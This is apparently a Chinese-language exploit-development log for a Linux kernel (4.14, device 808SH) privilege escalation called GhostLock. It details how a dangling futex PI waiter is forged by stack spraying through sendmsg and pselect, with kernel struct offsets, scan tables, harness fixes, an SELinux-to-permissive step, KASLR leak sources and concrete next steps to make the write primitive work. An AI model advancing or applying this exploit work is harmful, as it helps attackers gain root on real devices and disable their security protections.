所以真正卡住的是同一件事：**缺一个内核堆地址泄漏**（`CONFIRMED-DATA.md` §9 早就写了
"任意读 / 已知地址可控对象"是瓶颈）。

一旦拿到 pi_state（或任意 `rt_mutex`）的地址：
`waiter->lock = <真实 rt_mutex>` → `try_lock` 成功 → 走
`requeue_lock_waiter()` → `rt_mutex_dequeue/rt_mutex_enqueue` 用**我们控制的
`tree_entry`/`pi_tree_entry`/`prio`** 操作 rb 树 ⇒ 才是可写的原语。

## 20. 扫窗结论：prio 相等判据在本机不可用（2026-12-14 晚）

用监测脚本（`run_probe.sh`）做了系统扫描。判据：触发后立刻 `sched_setattr(nice=19)`，
若画中 `waiter->prio` 则 `rt_mutex_adjust_pi` 在**拿任何锁之前**返回 ⇒ `call_returned=1`；
画不中则进链 ⇒ `call_returned=0`。

| 覆盖窗口 | 来源 | 结果 |
|---|---|---|
| `[T-0x168, T-0x141]`（name 40B，8 字节步进全扫） | `sendmsg.name` | 全部 `call_returned=0` |
| `[T-0x1e8, T-0x169]`（iovstack 整段铺 139） | `sendmsg.iovstack` | `0` |
| `[T-0x1c9, T-0x141]`（name 128B 整段铺 139） | `sendmsg.name`（`WIDE139W`） | `0` |
| `[T-0x248, T-0x1c9]`（sendmmsg 的 address 段） | `sendmmsg + WIDE139W` | `0` |
| `[T-0x2c8, T-0x249]`（sendmmsg 的 iovstack 段） | `sendmmsg + IOV139` | `0` |

即 `[T-0x2c8, T-0x141]` 内**任何** 4 字节对齐位置填 139 都无法让判据成立。

⇒ 结论：本机 `rt_mutex_waiter_equal(waiter, task_to_waiter(task))` 的右侧
并不等于"我们在 `/proc/<tid>/stat` 里看到的 prio"。`task_to_waiter()` 是把 task 指针
当 waiter 用（读 `task+0x40`），这要求 `task_struct.prio` 恰好在 0x40；
本机这个偏移若不同，`right->prio` 读到的就是别的字段，**画任何 prio 都不会相等**。

这条判据可以宣布作废。回到 `[7]` 通道或换判据之前，必须先补同一个东西：
**一个合法的内核指针**（`struct rt_mutex *`），或者一次 `task_struct` 字段泄漏。

### 附带修掉的 harness 缺陷（都有真机证据）

1. `tgkill` 从来没发过（只有 `(void)g_waiter;`）——补上后**反而不触发悬空**：
   信号唤醒走 `handle_early_requeue_pi_wakeup()` 的干净回卷路径 ⇒ 用 `NO_SIG=1` 保留超时路径；
2. `PRE` 一度改成 nice=19，导致后面的 `sched_setattr(nice=19)` 变成 no-op，
   判据全部"瞬间返回 0"（假阳性）——已改回 nice=1；
3. `msg_namelen` 默认只有 40，`PRIO_OFF ≥ 0x28` 的档位其实没画进内核——扫描须配 `WIDE139W`（namelen=128）。

## 21. GhostLock 在本机的终点：卡在"缺一次 task_struct 读"（2026-12-14）

### 21.1 逻辑收口

`rt_mutex_adjust_pi()` 的顺序是固定的：

```c
	waiter = task->pi_blocked_on;
	if (!waiter || rt_mutex_waiter_equal(waiter, task_to_waiter(task))) return;  /* ← 唯一干净出口 */
	next_lock = waiter->lock;
	rt_mutex_adjust_prio_chain(task, RT_MUTEX_MIN_CHAINWALK, NULL, next_lock, NULL, task);
```

链内部 `if (next_lock != waiter->lock) goto out;` 读的是**同一处内存**，必然相等；
`orig_waiter` / `top_waiter` 在 `adjust_pi` 入口都是 NULL。所以：

> **`rt_mutex_waiter_equal()` 是唯一能让内核干净返回的闸门。**

而它比较的右边 `task_to_waiter(task)->prio` 就是 `*(u32 *)(task + 0x40)`。

### 21.2 实测：`task+0x40` 既不是 120 也不是 139

`__setscheduler()` 先改 `p->prio`，之后才调 `adjust_pi`，所以判据要求
"画进 waiter 的 prio == 调用后的 `p->prio`"：

| 配置 | 调用后 p->prio | 画的 prio | 结果 |
|---|---|---|---|
| `SAFE_PRIO`（nice 0→19） | 139 | 139 | `call_returned=0` |
| `PRIO120`（nice 1→0） | 120 | 120 | `call_returned=0` |
| 带 600ms 延时重测 120 | 120 | 120 | `call_returned=0` |
| 画 0 | — | 0 | **panic**（`lock` 被清零后踩 NULL） |

⇒ 本机 `task+0x40` 处的值不属于 {120,139,0}，即 **`task_struct.prio` 不在 0x40**。
`task_to_waiter()` 这个"把 task 指针当 waiter 用"的 hack 在本机构建上读的是别的字段。

### 21.3 因此

- GhostLock 的**悬空 `pi_blocked_on` 在本机是真实存在的**（触发后对同一 tid 的
  `sched_setattr` 永不返回，触发前正常返回 0）；
- 但**没有任何用户态可写的位置**能让 `rt_mutex_waiter_equal()` 成立
  （`[T-0x2c8, T-0x141]` 全窗 × {0,120,139} 都试过）；
- 于是必进链 → `lock = waiter->lock`（伪指针）→ `try_lock` 自旋并长期持有
  `task->pi_lock`。

**要往下走，必须先把 `task+0x40` 的真实值读出来**，也就是需要一次
`task_struct` 读原语或等价的堆地址泄漏。这条与 `CONFIRMED-DATA.md` §9
"最缺任意读 / 已知地址可控对象"完全一致。

### 21.4 三条可选路线（按投入排序）

1. **读 `task+0x40`**：任选一种小泄漏（例如某个 ioctl 返回未清零的栈/堆字段）；
2. **给 `waiter->lock` 一个真实的 `struct rt_mutex *`**：需要 `futex_pi_state`
   的 kmalloc-128 地址（KernelSnitch 目前只覆盖 `mm_struct`）；
3. **放弃 GhostLock**，改用已有的回收能力去啃 kgsl/binder 的新洞。

## 22. 路 1 / 路 2 的可行性结论（2026-12-14 收尾）

### 22.1 路 1（读 `task+0x40`）：不可行

`rt_mutex_waiter_equal()` 只能做**等值**比较，没有大小/序关系可用，
所以它不能当"读出值"的 oracle。而且设备符号表直接给出了答案：

```
4.14 task_struct（offsets.h，来源 808SH kallsyms）：
  prio 0xa8 / normal_prio 0xb0 / pi_lock 0x8c4 / pi_blocked_on 0x8e8
```

`task_to_waiter(task)->prio` 读的是 `task+0x40`，而本机 `prio` 在 **0xa8** ⇒
这个 hack 在本机构建上读的是某个无关字段。**该闸门在本机不可满足**，无需再猜。

（旁证：`§21` 实测 120/139/0 全不成立。）

### 22.2 路 2（给 `waiter->lock` 一个合法指针）：缺地址来源

链在 `owner == NULL` 时会干净结束，所以理论上只需要一个"全零且可写"的内核地址。
两个来源都试过了：

| 来源 | 结论 |
|---|---|
| `~/sym/kernel.elf`（808SH boot 镜像 kallsyms） | **只有 `t`/`T` 文本符号**（97042 + 28497 个），`b`/`B` 数据符号为 0 ⇒ 拿不到 `.bss` 地址 |
| KernelSnitch | 只覆盖 `mm_struct`（`0x380`/order-3），验证器写死按 mm 字段；`futex_pi_state` 在 kmalloc-128，需另写验证器 |

文本地址不可用（只读，`try_lock` 写入即 fault）。

### 22.3 结论

GhostLock 卡死的根因与 `CONFIRMED-DATA.md` §9 完全一致：
**缺一个可写内核地址（或任意读）**。现有三个泄漏源都给不出它：

- kgsl `dma_fence` → 只有 KASLR slide（且是文本符号级）；
- KernelSnitch → 只有 `mm_struct` + 其 slab 页基址；
- 808SH 符号表 → 只有文本符号。

要继续这条路，必须先补一个数据侧泄漏（`.bss`/堆对象地址）。否则按 §21.4 第 3 条，
把已经建好的 kmalloc-256/512 回收能力转到 kgsl/binder 的新洞上更划算。

## 23. 为什么这条链一直写不出来：**pselect 载体结构性够不到 waiter**（2026-12-14 14:06）

仓库的写原语用 `pselect` 的 fd_set 作栈上载体（`fops.c` 的
`pselect_put_waiter_word()` + `set_pselect_write_mode()`）。设备内核里有一条硬限制：

```c
/* include/linux/poll.h */
#define FRONTEND_STACK_ALLOC   256
#define SELECT_STACK_ALLOC     FRONTEND_STACK_ALLOC

/* fs/select.c  core_sys_select() */
long stack_fds[SELECT_STACK_ALLOC/sizeof(long)];      /* 256 字节 */
size = FDS_BYTES(n);                                  /* = n/8 */
if (size > sizeof(stack_fds) / 6)                     /* 6 张位图 */
        bits = kvmalloc(6 * size, GFP_KERNEL);        /* ← 不再上栈 */
```

推导：

```
每张位图 ≤ 256/6 = 42 字节  ⇒  nfds ≤ 42*8 = 336 bit
三张位图连续铺在栈上       ⇒  最多 126 字节
仓库用的 nfds=320          ⇒  120 字节  → [T-0x210, T-0x198)
```

而真实的 `rt_mutex_waiter` 在 **`T-0x190`（0x50 字节）⇒ `[T-0x190, T-0x140]`**。

> **载体窗口的终点 `T-0x198` 与 waiter 的起点 `T-0x190` 相差 8 字节，
> 永远不重叠。** 而且 nfds 再往上加（>336）内核就改用 `kvmalloc`，
> 栈上连 fd_set 都没有了 —— 也就是说 **这条路从设计上就不可能画出假 waiter**。

这解释了仓库长久以来的现象：`[1/4] SELinux -> permissive` 之前一切正常
（offset、slide、task 寻址、KernelSnitch 都在工作），一到真正写入就 panic；
也解释了当年把 target 改成死 padding 时"即使 rb_erase 写成功也没反应"的误判
—— 写入从来没有发生过。

### 修法：换载体（`sendmsg`，不是 `pselect`）

本仓库的探针 `audit/probe/ghost_chain_probe2.c` 已经证明 `sendmsg` 的栈帧可以画到 waiter：

| 载体 | 覆盖区间 | 是否含 `[T-0x190, T-0x140]` |
|---|---|---|
| `pselect`（nfds≤336） | `[T-0x210, T-0x198)` | ❌ 差 8 字节，且无法再加 |
| `sendmsg` iovstack | `[T-0x1e8, T-0x169]` | 部分 |
| `sendmsg` name | `[T-0x168, T-0xe9]` | 部分 |
| **`sendmsg` 两段合计** | **`[T-0x1e8, T-0xe9]`** | ✅ 完整覆盖 |

而且实测已经证明这个载体的喷洒是被内核读到的：同一窗口填 `0` 会 panic、
填 `139` 不会 —— 差别就来自画进去的值。

### 落地步骤

1. `fops.c` 的写路线改用 `sendmsg` 载体（iov 数组铺 `[T-0x1e8,T-0x169]`，
   `msg_name` 铺 `[T-0x168,T-0xe9]`），按 `word` 索引映射到这两段；
2. `PSELECT_SHIFT` 那套词索引逻辑保留，只换"写到哪段栈"；
3. 用 `audit/probe/run_gl.sh` 做对照：设备掉线 = 失败，`alive after Ns` = 通过。
